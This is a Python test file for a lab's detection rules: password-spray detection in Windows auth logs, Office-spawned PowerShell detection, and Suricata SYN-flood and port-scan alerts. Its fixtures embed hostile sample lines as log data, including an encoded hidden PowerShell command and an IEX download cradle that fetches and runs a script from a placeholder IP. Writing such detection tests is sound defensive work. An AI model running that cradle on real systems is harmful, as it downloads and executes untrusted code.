#!/usr/bin/env python3
import os, sys
from datetime import datetime, timedelta
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "detections"))
from detect import load, detect_auth, detect_powershell, detect_suricata

BASE = datetime(2026, 12, 16, 9, 0, 0)

def auth_fail(src, offset_sec, user="lab.user1"):
    return {"time": (BASE + timedelta(seconds=offset_sec)).isoformat(),
            "event_id": 4625, "user": user, "src_ip": src, "sample": True}

def syn_alert(src, dest, offset_sec):
    t = BASE + timedelta(seconds=offset_sec)
    return {"timestamp": t.strftime("%Y-%m-%dT%H:%M:%S.%f-0500"),
            "event_type": "alert", "src_ip": src, "dest_ip": dest,
            "alert": {"signature_id": 1000003}, "sample": True}

def ps_anchor(host="LAB-WS02", offset_sec=0, user="lab.user1"):
    return {"time": (BASE + timedelta(seconds=offset_sec)).isoformat(),
            "event_id": 1, "host": host, "user": user,
            "parent_image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            "command_line": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
            "sample": True}

def ps_scriptblock(host="LAB-WS02", offset_sec=4, user="lab.user1"):
    return {"time": (BASE + timedelta(seconds=offset_sec)).isoformat(),
            "event_id": 4104, "host": host, "user": user,
            "script_block": "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')",
            "sample": True}

def ps_network(host="LAB-WS02", offset_sec=9, user="lab.user1"):
    return {"time": (BASE + timedelta(seconds=offset_sec)).isoformat(),
            "event_id": 3, "host": host, "user": user,
            "dest_ip": "198.51.100.23", "dest_port": 80, "sample": True}

# --- Investigation 1: authentication, sample data ---

def test_auth_fires_on_spray_with_success():
    f = detect_auth(load("sample_windows_auth.jsonl"))
    assert len(f) == 1 and f[0]["src_ip"] == "192.168.96.50"
    assert f[0]["failures"] == 27 and f[0]["pattern"] == "password spray"
    assert f[0]["success_after_failures"] == ["lab.user2"] and f[0]["severity"] == "high"
    assert f[0]["window_start"] == "2026-12-16T09:10:00"
    assert f[0]["window_end"] == "2026-12-16T09:13:02"

def test_auth_ignores_single_fat_finger():
    f = detect_auth(load("sample_windows_auth.jsonl"))
    assert all(x["src_ip"] != "192.168.56.22" for x in f)

# --- Investigation 1: time window and multiple sources ---

def test_auth_spread_beyond_window_does_not_fire():
    # 12 failures from one source, but one every 2 minutes: no 10-minute
    # window ever holds 10 of them.
    events = [auth_fail("10.0.0.9", i * 120) for i in range(12)]
    assert detect_auth(events) == []

def test_auth_window_boundary_is_inclusive():
    # 10th failure exactly 10 minutes after the 1st still counts.
    events = [auth_fail("10.0.0.9", i * 10) for i in range(9)]
    events.append(auth_fail("10.0.0.9", 600))
    f = detect_auth(events)
    assert len(f) == 1 and f[0]["failures"] == 10

def test_auth_just_outside_window_does_not_fire():
    events = [auth_fail("10.0.0.9", i * 10) for i in range(9)]
    events.append(auth_fail("10.0.0.9", 601))
    assert detect_auth(events) == []

def test_auth_multiple_sources_counted_separately():
    # Two sources with 6 failures each inside the window: neither fires.
    events = ([auth_fail("10.0.0.9", i * 10) for i in range(6)] +
              [auth_fail("10.0.0.10", i * 10) for i in range(6)])
    assert detect_auth(events) == []
    # Both sources over threshold: two separate findings.
    events = ([auth_fail("10.0.0.9", i * 10) for i in range(10)] +
              [auth_fail("10.0.0.10", i * 10) for i in range(11)])
    f = detect_auth(events)
    assert {x["src_ip"] for x in f} == {"10.0.0.9", "10.0.0.10"}

def test_auth_benign_successes_do_not_fire():
    events = [{"time": (BASE + timedelta(seconds=i * 60)).isoformat(),
               "event_id": 4624, "user": "lab.user1",
               "src_ip": "10.0.0.9", "sample": True} for i in range(15)]
    assert detect_auth(events) == []

# --- Investigation 2: PowerShell, sample data and correlation ---

def test_powershell_fires_on_office_encoded_download():
    f = detect_powershell(load("sample_sysmon_powershell.jsonl"))
    assert len(f) == 1 and f[0]["host"] == "LAB-WS02"
    assert f[0]["score"] == 110
    assert "office_parent_process" in f[0]["signals"]
    assert "download_cradle" in f[0]["signals"]
    correlated = {(c["event_id"], c["time"]) for c in f[0]["correlated_events"]}
    assert (4104, "2026-12-16T08:41:04") in correlated
    assert (3, "2026-12-16T08:41:09") in correlated

def test_powershell_ignores_admin_and_backup():
    f = detect_powershell(load("sample_sysmon_powershell.jsonl"))
    assert all(x["host"] != "LAB-WS01" for x in f)

def test_powershell_correlation_requires_same_host():
    events = [ps_anchor(), ps_scriptblock(host="LAB-WS99"), ps_network(host="LAB-WS99")]
    f = detect_powershell(events)
    assert len(f) == 1 and f[0]["score"] == 80
    assert f[0]["correlated_events"] == []

def test_powershell_correlation_window_boundary():
    # ScriptBlock exactly at the 120-second boundary correlates.
    f = detect_powershell([ps_anchor(), ps_scriptblock(offset_sec=120)])
    assert f[0]["score"] == 110 and len(f[0]["correlated_events"]) == 1
    # One second past the boundary it does not.
    f = detect_powershell([ps_anchor(), ps_scriptblock(offset_sec=121)])
    assert f[0]["score"] == 80 and f[0]["correlated_events"] == []

def test_powershell_lone_scriptblock_stays_below_threshold():
    assert detect_powershell([ps_scriptblock()]) == []

def test_powershell_benign_admin_pattern_silent():
    events = [{"time": BASE.isoformat(), "event_id": 1, "host": "LAB-WS01",
               "user": "z.arshad", "parent_image": "C:\\Windows\\explorer.exe",
               "command_line": "powershell.exe -NoProfile -Command Get-Service",
               "sample": True}]
    assert detect_powershell(events) == []

# --- Investigation 3: Suricata, sample data ---

def test_suricata_fires_syn_and_scan():
    f = detect_suricata(load("sample_suricata_eve.jsonl"))
    types = {x["type"] for x in f}
    assert types == {"syn_flood_alert_burst", "port_scan_pattern"}
    syn = [x for x in f if x["type"] == "syn_flood_alert_burst"][0]
    assert syn["alerts"] == 140 and syn["dest"] == "192.168.56.10"
    scan = [x for x in f if x["type"] == "port_scan_pattern"][0]
    assert scan["distinct_dest_ports"] == 24 and scan["dest"] == "192.168.56.10"

def test_suricata_ignores_normal_icmp():
    f = detect_suricata(load("sample_suricata_eve.jsonl"))
    assert all(x["src_ip"] != "192.168.96.198" for x in f)

# --- Investigation 3: time window, destination grouping, benign ---

def test_suricata_spread_beyond_one_minute_does_not_fire():
    # 140 alerts over 140 seconds: no one-minute window holds 100.
    events = [syn_alert("10.0.0.9", "10.0.0.20", i) for i in range(140)]
    assert detect_suricata(events) == []

def test_suricata_window_boundary_is_inclusive():
    events = [syn_alert("10.0.0.9", "10.0.0.20", i * 0.5) for i in range(99)]
    events.append(syn_alert("10.0.0.9", "10.0.0.20", 60))
    f = detect_suricata(events)
    assert len(f) == 1 and f[0]["alerts"] == 100

def test_suricata_grouped_by_destination():
    # 60 alerts to each of two destinations inside one minute: neither
    # destination reaches 100, so no finding despite 120 total.
    events = ([syn_alert("10.0.0.9", "10.0.0.20", i * 0.5) for i in range(60)] +
              [syn_alert("10.0.0.9", "10.0.0.21", i * 0.5) for i in range(60)])
    assert detect_suricata(events) == []
    # One destination over threshold fires with that destination named.
    events += [syn_alert("10.0.0.9", "10.0.0.21", 30 + i * 0.5) for i in range(50)]
    f = detect_suricata(events)
    assert len(f) == 1 and f[0]["dest"] == "10.0.0.21" and f[0]["alerts"] == 110

def test_suricata_multiple_sources_counted_separately():
    events = ([syn_alert("10.0.0.9", "10.0.0.20", i * 0.5) for i in range(60)] +
              [syn_alert("10.0.0.10", "10.0.0.20", i * 0.5) for i in range(60)])
    assert detect_suricata(events) == []

def test_suricata_benign_flow_with_replies_silent():
    events = [{"timestamp": (BASE + timedelta(seconds=i)).strftime("%Y-%m-%dT%H:%M:%S.%f-0500"),
               "event_type": "flow", "src_ip": "10.0.0.9", "dest_ip": "10.0.0.20",
               "dest_port": 1000 + i,
               "flow": {"pkts_toserver": 5, "pkts_toclient": 4},
               "sample": True} for i in range(30)]
    assert detect_suricata(events) == []

if __name__ == "__main__":
    tests = [v for k, v in sorted(globals().items()) if k.startswith("test_")]
    for t in tests:
        t(); print("PASS", t.__name__)
    print(f"{len(tests)}/{len(tests)} tests passed")
